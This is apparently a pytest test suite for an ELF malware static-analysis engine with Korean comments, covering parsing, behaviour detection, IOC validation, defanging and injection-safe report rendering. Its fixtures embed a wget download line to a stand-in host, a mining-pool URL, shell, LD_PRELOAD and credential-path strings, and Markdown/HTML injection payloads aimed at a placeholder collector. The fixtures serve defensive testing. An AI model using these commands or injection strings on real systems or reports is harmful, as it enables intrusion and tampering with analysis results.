import json
from pathlib import Path

import numpy as np
import pytest

from elf_engine import elf as E
from elf_engine.evidence import collect, collect_anomalies, validate_ioc
from elf_engine.features import FEATURE_NAMES, N_FEATURES, analyze
from elf_engine.knowledge import API_RULES, BEHAVIORS, STRING_RULES, TECHNIQUES, norm_api
from elf_engine.report import build, describe, render
from elf_engine.textsafe import code, defang

from elfgen import ET_EXEC, build_elf

# 제어 문자와 역슬래시는 글자 그대로 적지 않고 번호로 만든다(편집기·도구가 바꿔 버리지 않게)
BS, ESC, RLO, NL = chr(92), chr(0x1B), chr(0x202E), chr(10)
REAL_ELF = Path(r"C:\Program Files\WSL\tools\init")     # WSL 이 깔린 Windows 에 있는 리눅스 실행 파일


def _vec(an) -> dict:
    return dict(zip(FEATURE_NAMES, an.vector))


def _behaviors(data: bytes) -> dict:
    return {b["behavior"]: b for b in collect(analyze(data))["behaviors"]}


def test_feature_names_are_unique_and_safe():
    assert len(set(FEATURE_NAMES)) == N_FEATURES
    assert not any(c in n for n in FEATURE_NAMES for c in '"[]{}:, ')


def test_every_named_feature_has_a_description():
    named = [n for n in FEATURE_NAMES if n.split(".")[0] not in ("imph", "byte", "bent")]
    assert [n for n in named if describe(n) == n] == []


def test_knowledge_tables_are_consistent():
    for beh, _ in API_RULES.values():
        assert beh in BEHAVIORS
    for beh, _, _ in STRING_RULES:
        assert beh in BEHAVIORS
    for _, techs, _ in BEHAVIORS.values():
        assert techs and all(t in TECHNIQUES for t in techs)


def test_non_elf_input_gets_a_vector_but_no_elf_flag():
    an = analyze(b"hello, this is a plain text file, not an executable\n" * 50)
    assert not an.elf_ok and an.error.startswith("ELF 형식 아님")
    assert an.vector.shape == (N_FEATURES,) and np.isfinite(an.vector).all()
    assert an.vector[FEATURE_NAMES.index("gen.elf_ok")] == 0
    assert analyze(b"").vector.shape == (N_FEATURES,)
    assert not analyze(b"MZ" + b"\x00" * 200).elf_ok          # Windows 실행 파일의 머리


@pytest.mark.parametrize("bits,little,machine", [(64, True, 62), (32, True, 3), (32, False, 8), (64, False, 21)])
def test_dynamic_elf_is_parsed(bits, little, machine):
    data = build_elf(bits=bits, little=little, machine=machine, needed=("libc.so.6", "libcrypto.so.3"),
                     imports=("ptrace", "execve", "readdir64"), exports=("plugin_init",),
                     local_funcs=("main", "helper"))
    p = E.parse(data)
    assert (p.bits, p.little, p.machine) == (bits, little, machine)
    assert p.interp == "/lib64/ld-linux-x86-64.so.2"
    assert p.needed == ["libc.so.6", "libcrypto.so.3"]
    assert p.imports == ["ptrace", "execve", "readdir64"] and p.n_exports == 1
    assert p.static_funcs == ["main", "helper"] and p.has_symtab
    assert p.section_headers_ok and p.has_sysv_hash and not p.notes
    an = analyze(data)
    v = _vec(an)
    assert an.elf_ok and an.info["linking"] == "동적 링크" and an.info["file_type"] == "PIE 실행 파일"
    assert v["gen.is_pie"] == 1 and v["gen.is_static"] == 0 and v["gen.is_stripped"] == 0
    assert v["imp.n_imports"] == 3 and v["imp.n_needed"] == 2 and v["imp.lib.libcrypto"] == 1
    assert v["imp.b.ptrace"] == 1 and v["imp.b.exec"] == 1 and v["imp.b.filedisc"] == 1
    assert v["env.is_64bit"] == (bits == 64) and v["env.is_big_endian"] == (not little)
    assert 0 < v["gen.file_entropy"] <= 8
    assert abs(sum(v[f"byte.hist_{i:02x}"] for i in range(256)) - 1) < 1e-4
    assert abs(sum(v[n] for n in FEATURE_NAMES if n.startswith("bent.")) - 1) < 1e-4
    assert sum(v[n] for n in FEATURE_NAMES if n.startswith("imph.")) == 3


@pytest.mark.parametrize("sysv_hash", [True, False])
def test_imports_are_read_without_section_headers(sysv_hash):
    data = build_elf(imports=("memfd_create", "fexecve"), section_headers=False, sysv_hash=sysv_hash)
    p = E.parse(data)
    assert not p.sections and not p.section_headers_ok
    assert p.imports == ["memfd_create", "fexecve"] and p.needed == ["libc.so.6"]
    assert "memexec" in _behaviors(data)


def test_api_names_are_normalised():
    assert norm_api("readdir64") == "readdir"
    assert norm_api("__ptrace") == "ptrace"
    assert norm_api("__libc_system") == "system"
    assert norm_api("__GI_execve") == "execve"
    assert norm_api("printf") == "printf"


def test_behaviours_come_from_imports_strings_and_static_symbols():
    rodata = b"\x00".join([
        b"/etc/cron.d/0update", b"LD_PRELOAD", b"wget http://dl.example-host.top/a.sh -O /tmp/.xd",
        b"stratum+tcp://pool.example-host.top:3333", b"/usr/bin/sh -c id", b"/tmp/.X11-unix/X0", b""])
    data = build_elf(imports=("ptrace", "system", "socket"), rodata=rodata)
    behs = _behaviors(data)
    for name in ("ptrace", "shell", "socket", "cron", "ldpreload", "download", "mining", "hiddenpath"):
        assert name in behs, name
    assert behs["ptrace"]["support"][0] == {"type": "import", "function": "ptrace", "weight": 3}
    assert behs["ptrace"]["techniques"][0]["id"] == "T1055.008"
    for name in ("cron", "shell", "hiddenpath", "mining"):
        s = next(x for x in behs[name]["support"] if x["type"] == "string")
        assert data[s["offset"]:s["offset"] + len(s["value"])] == s["value"].encode(), name
    hidden = next(x for x in behs["hiddenpath"]["support"] if x["type"] == "string")
    assert hidden["value"] == "/tmp/.xd" and hidden["occurrences"] == 1        # X 서버 소켓 경로는 세지 않는다

    static = build_elf(interp="", needed=(), etype=ET_EXEC, machine=8, bits=32, little=False,
                       local_funcs=("__ptrace", "main"))
    an = analyze(static)
    assert an.info["linking"] == "정적 링크" and an.info["file_type"] == "실행 파일" and not an.imports
    assert _behaviors(static)["ptrace"]["support"][0]["type"] == "symbol"
    # 동적 링크 파일에서는 안에 든 함수 이름을 행위 근거로 쓰지 않는다(가져오는 함수가 따로 있으므로)
    assert "ptrace" not in _behaviors(build_elf(local_funcs=("ptrace",)))


def test_benign_looking_strings_do_not_fire():
    rodata = b"\x00".join([b"flush -c is not supported", b"usage: prog [-c config] file", b"crash -c 3",
                           b"/tmp/.X11-unix", b"/etc/passwd-", b"refresh rm -f cache", b""])
    behs = _behaviors(build_elf(rodata=rodata))
    assert "shell" not in behs and "hiddenpath" not in behs and "creds" not in behs


def test_structure_anomalies():
    assert collect_anomalies(analyze(build_elf(imports=("puts",)))) == []
    an = analyze(build_elf(rwx=True, exec_stack=True, section_headers=False))
    assert {"rwx_segment", "exec_stack", "no_section_headers"} <= {a["code"] for a in collect_anomalies(an)}
    an = analyze(build_elf(overlay=b"\xaa" * 8192))
    assert an.info["overlay_size"] == 8192
    assert "large_overlay" in {a["code"] for a in collect_anomalies(an)}


def test_packing_evidence():
    behs = _behaviors(build_elf(text_name="UPX0", rodata=b"UPX!\x00"))
    assert behs["packing"]["strength"] == "강함"
    assert all(s["type"] == "structure" for s in behs["packing"]["support"])
    assert "packing" not in _behaviors(build_elf())


def test_damaged_files_never_raise():
    good = build_elf(imports=("ptrace",), exports=("x",), local_funcs=("main",), rodata=b"/etc/shadow\x00")
    rng = np.random.default_rng(0)
    cases = [good[:n] for n in range(0, len(good), 13)]
    for _ in range(400):
        b = bytearray(good)
        for pos in rng.integers(0, len(b), size=int(rng.integers(1, 6))):
            b[int(pos)] = int(rng.integers(0, 256))
        cases.append(bytes(b))
    for bits, little in ((64, True), (32, False)):
        base = build_elf(bits=bits, little=little, imports=("ptrace",), local_funcs=("main",))
        for off in range(16, 64, 2):                      # 헤더의 크기·개수·위치 칸을 극단값으로
            for fill in (b"\xff\xff", b"\x00\x00", b"\xff\x7f"):
                cases.append(base[:off] + fill + base[off + 2:])
    for data in cases:
        an = analyze(data)
        assert an.vector.shape == (N_FEATURES,) and np.isfinite(an.vector).all()
        assert not an.error.startswith("ELF 해석 중 오류"), an.error
        collect(an)


@pytest.mark.parametrize("kind,value,status", [
    ("ipv4", "8.8.8.8", "verified"),
    ("ipv4", "10.0.0.1", "valid-unverified"),
    ("ipv4", "6.1.0.0", "valid-unverified"),
    ("ipv4", "2.5.29.14", "valid-unverified"),
    ("ipv4", "93.184.216.34", "verified"),
    ("url", "http://update.example-host.top/a?b=1", "verified"),
    ("url", "https://www.gnu.org/licenses/", "valid-unverified"),
    ("url", "http://c2.example.invalid/x", "valid-unverified"),
    ("url", "http://www.example.com/x", "valid-unverified"),
    ("email", "user@example.org", "valid-unverified"),
    ("url", "http://notexample.com/x", "verified"),
    ("url", "http://not a host/", "invalid"),
    ("email", "someone@example-host.top", "verified"),
])
def test_ioc_labels(kind, value, status):
    assert validate_ioc(kind, value)[0] == status


@pytest.mark.skipif(not REAL_ELF.exists(), reason="WSL 이 깔려 있지 않다")
def test_real_elf_is_parsed():
    an = analyze(REAL_ELF.read_bytes())
    v = _vec(an)
    assert an.elf_ok, an.error
    assert an.info["elf_kind"].startswith("ELF64") and an.segments
    assert v["sec.n_load"] == len(an.segments) >= 1 and v["sec.n_load_exec"] >= 1
    assert v["gen.entry_outside_load"] == 0 and 0 < v["gen.file_entropy"] <= 8
    assert isinstance(collect(an)["behaviors"], list)


# ---- 보고서

def test_report_without_a_model_gives_evidence_only(tmp_path):
    path = tmp_path / "sample.bin"
    path.write_bytes(build_elf(imports=("ptrace", "memfd_create"),
                               rodata=b"/etc/ld.so.preload\x00http://dl.example-host.top/a\x00"))
    rep = build(path)
    assert rep["verdict"]["label"] == "점수 없음" and rep["verdict"]["score"] is None
    assert rep["engine"]["model_variant"] is None and "reasoning" not in rep
    text = render(rep)
    assert "모델 없음" in text and "## 모델이 본 근거" not in text
    assert "T1055.008" in text and "T1574.006" in text
    assert "hxxp://dl[.]example-host[.]top/a" in text and "http://" not in text
    json.dumps(rep)                                             # 구조화 보고서는 JSON 으로 쓸 수 있어야 한다


def test_train_load_and_scan_with_a_model(tmp_path):
    from elf_engine.model import Engine, train
    rng = np.random.default_rng(0)
    n = 600
    X = rng.random((n, N_FEATURES), dtype=np.float32)
    y = (X[:, FEATURE_NAMES.index("imp.n_suspicious")] + 0.15 * rng.standard_normal(n) > 0.5).astype(np.int8)
    np.savez_compressed(
        tmp_path / "f.npz", X=X, y=y, split=np.where(np.arange(n) < 450, "train", "val"),
        group=np.asarray([f"g{i % 150}" for i in range(n)]),
        sample_id=np.asarray([f"s{i}" for i in range(n)]), names=np.asarray(json.dumps(FEATURE_NAMES)))
    meta = train(tmp_path / "f.npz", tmp_path / "m")
    robust = meta["variants"]["robust"]
    used = {FEATURE_NAMES[i] for i in robust["used_index"]}
    assert set(meta["variants"]) == {"robust", "full"}
    assert not any(name.startswith("env.") for name in used) and "gen.is_static" not in used
    assert robust["val"]["auroc"] > 0.8 and robust["threshold_benign"] <= robust["threshold_malicious"]
    path = tmp_path / "x.bin"
    path.write_bytes(build_elf(imports=("ptrace",)))
    rep = build(path, Engine.load(tmp_path / "m"))
    assert rep["verdict"]["label"] in ("악성 의심", "불확실", "정상 추정") and 0 <= rep["verdict"]["score"] <= 1
    text = render(rep)
    assert "모델 robust" in text and "## 모델이 본 근거" in text and "## 설명 점검" in text
    json.dumps(rep)


def test_cli_scan_without_a_model(tmp_path, capsys):
    from elf_engine.__main__ import main
    elf, other = tmp_path / "a.bin", tmp_path / "b.txt"
    elf.write_bytes(build_elf(imports=("ptrace",)))
    other.write_bytes(b"plain text")
    assert main(["scan", str(elf)]) == 0
    assert "# ELF 정적 분석 보고서" in (out := capsys.readouterr().out) and "점수 없음" in out
    assert main(["scan", str(other), "--json", str(tmp_path / "b.json")]) == 0
    assert "판정 불가" in capsys.readouterr().out
    assert json.loads((tmp_path / "b.json").read_text(encoding="utf-8"))["verdict"]["label"] == "판정 불가"


# ---- 파일에서 나온 값이 글 보고서에서 Markdown 으로 해석되지 않는가

def _outside_code_spans(text: str) -> str:
    """코드 표기 밖에 남는 글자만 돌려준다(CommonMark 규칙: 같은 길이의 백틱 줄이 닫는다)."""
    out = []
    for line in text.splitlines():
        i = 0
        while i < len(line):
            if line[i] != "`":
                out.append(line[i])
                i += 1
                continue
            j = i
            while j < len(line) and line[j] == "`":
                j += 1
            n, k, close = j - i, j, -1
            while k < len(line):
                if line[k] != "`":
                    k += 1
                    continue
                e = k
                while e < len(line) and line[e] == "`":
                    e += 1
                if e - k == n:
                    close = e
                    break
                k = e
            if close < 0:          # 닫는 줄이 없으면 백틱은 그냥 글자다
                out.append(line[i:j])
                i = j
            else:
                i = close
        out.append(NL)
    return "".join(out)


def test_outside_code_spans_helper():
    assert _outside_code_spans("a `b` c ``d`e`` f") == "a  c  f" + NL
    assert _outside_code_spans("a `b c") == "a `b c" + NL


def test_code_span_cannot_be_closed_from_inside():
    assert code("abc") == "`abc`"
    assert code("a`b") == "``a`b``"
    assert code("`x`") == "`` `x` ``"
    assert code("a``b`") == "``` a``b` ```"
    assert code("a" + ESC + "[31mb" + RLO + "c" + NL + "d") == "`a" + BS + "x1b[31mb" + BS + "u202ec" + BS + "x0ad`"
    for hostile in ("`", "``", "x`y``z```", "![a](b)", "<script>", " lead", "한글 이름"):
        assert _outside_code_spans("앞 " + code(hostile) + " 뒤") == "앞  뒤" + NL


def test_defang():
    assert defang("url", "http://a.example.com/x.png?u=https://b.example") == "hxxp://a[.]example[.]com/x.png?u=hxxps://b.example"
    assert defang("url", "FTP://user@h.example/") == "fxp://user[@]h[.]example/"
    assert defang("ipv4", "203.0.113.7") == "203[.]0[.]113[.]7"
    assert defang("email", "a.b@example.com") == "a.b[@]example[.]com"
    assert "http://" not in defang("path", "see http://x.example")


def test_file_strings_cannot_inject_markdown_into_the_report(tmp_path):
    path = tmp_path / "n`![f](x)(b).txt"                      # Windows 가 허용하는 글자만
    path.write_bytes(b"plain text, not a program\x00"
                     b"sh -c echo ![x](http://collector.example.invalid/p.png) `y` ``z``\x00"
                     b"<img src=http://collector.example.invalid/q>\x00"
                     b"http://update.example-host.top/a?b=1)](http://collector.example.invalid/r\x00")
    rep = build(path)
    assert rep["verdict"]["label"] == "판정 불가" and rep["verdict"]["detail"]
    assert any(i["value"].startswith("http://collector.example.invalid") for i in rep["iocs"])   # JSON 은 원래 값
    assert any(b["behavior"] == "shell" for b in rep["behaviors"])
    text = render(rep)
    assert "hxxp://collector[.]example[.]invalid/p.png" in text
    assert "http://" not in text
    outside = _outside_code_spans(text)
    for needle in ("collector", "update.example", "![", "](", "<img", "echo"):
        assert needle not in outside, needle


def test_hostile_elf_names_are_quoted_in_the_report(tmp_path):
    lib = "libc.so.6`" + NL + "## Verdict" + NL + "**benign** [a](http://h.example.invalid/x)"
    interp = "/lib/ld.so`![i](u)<b>" + RLO
    path = tmp_path / "x.bin"
    path.write_bytes(build_elf(interp=interp.encode("utf-8"), needed=(lib.encode("utf-8"),), imports=("ptrace",)))
    rep = build(path)
    assert rep["verdict"]["label"] == "점수 없음"
    assert rep["file"]["needed"] == [lib.encode("utf-8").decode("latin-1")]     # JSON 은 원래 바이트 그대로
    text = render(rep)
    assert RLO not in text and "http://" not in text
    assert not any(line.startswith("## Verdict") for line in text.splitlines())
    outside = _outside_code_spans(text)
    for needle in ("benign", "Verdict", "[a](", "![i]", "<b>", "h.example", "h[.]example"):
        assert needle not in outside, needle
